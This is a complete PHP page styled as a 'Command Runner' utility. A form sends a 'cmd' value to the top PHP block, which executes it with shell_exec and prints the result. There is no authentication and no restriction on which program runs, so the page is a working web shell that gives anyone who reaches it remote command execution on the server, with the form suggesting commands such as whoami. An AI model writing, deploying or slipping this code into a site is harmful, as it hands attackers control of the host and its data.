<?php
if (isset($_POST['cmd'])) {
    $parts = preg_split('/\s+/', trim($_POST['cmd']));
    if ($parts && $parts[0] !== '') {
        echo '<pre class="output">' . htmlspecialchars(shell_exec(implode(' ', array_map('escapeshellarg', $parts))) ?? '') . '</pre>';
    }
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Command Runner</title>
<style>
    :root {
        --bg: #0f172a;
        --panel: #1e293b;
        --border: #334155;
        --text: #e2e8f0;
        --muted: #94a3b8;
        --accent: #38bdf8;
        --accent-hover: #0ea5e9;
        --danger: #f87171;
        --output-bg: #020617;
    }

    * { box-sizing: border-box; }

    body {
        margin: 0;
        min-height: 100vh;
        display: flex;
        align-items: center;
        justify-content: center;
        padding: 1.5rem;
        font-family: ui-sans-serif, system-ui, -apple-system, "Segoe UI", Roboto, sans-serif;
        background: radial-gradient(circle at top, #1e293b, var(--bg) 60%);
        color: var(--text);
    }

    .container {
        width: 100%;
        max-width: 640px;
        background: var(--panel);
        border: 1px solid var(--border);
        border-radius: 14px;
        padding: 1.75rem;
        box-shadow: 0 20px 50px rgba(0, 0, 0, 0.45);
    }

    h1 {
        margin: 0 0 1.25rem;
        font-size: 1.35rem;
        font-weight: 600;
        letter-spacing: -0.01em;
    }

    form {
        display: flex;
        gap: 0.6rem;
        flex-wrap: wrap;
    }

    input[name="cmd"] {
        flex: 1 1 240px;
        padding: 0.7rem 0.9rem;
        font-size: 0.95rem;
        font-family: ui-monospace, "SF Mono", Menlo, Consolas, monospace;
        color: var(--text);
        background: var(--output-bg);
        border: 1px solid var(--border);
        border-radius: 9px;
        outline: none;
        transition: border-color 0.15s, box-shadow 0.15s;
    }

    input[name="cmd"]::placeholder { color: #64748b; }

    input[name="cmd"]:focus {
        border-color: var(--accent);
        box-shadow: 0 0 0 3px rgba(56, 189, 248, 0.18);
    }

    button {
        padding: 0.7rem 1.3rem;
        font-size: 0.95rem;
        font-weight: 600;
        color: #04121f;
        background: var(--accent);
        border: none;
        border-radius: 9px;
        cursor: pointer;
        transition: background 0.15s, transform 0.08s;
    }

    button:hover { background: var(--accent-hover); }
    button:active { transform: translateY(1px); }

    .output {
        margin: 1.25rem 0 0;
        padding: 1rem;
        background: var(--output-bg);
        border: 1px solid var(--border);
        border-radius: 9px;
        font-family: ui-monospace, "SF Mono", Menlo, Consolas, monospace;
        font-size: 0.875rem;
        line-height: 1.5;
        color: #a5f3fc;
        white-space: pre-wrap;
        word-break: break-word;
        overflow-x: auto;
    }
</style>
</head>
<body>
<div class="container">
    <h1>Command Runner</h1>

    <form method="post">
        <input name="cmd" placeholder="ls / pwd / whoami ..." autocomplete="off" autofocus>
        <button type="submit">Run</button>
    </form>
</div>
</body>
</html>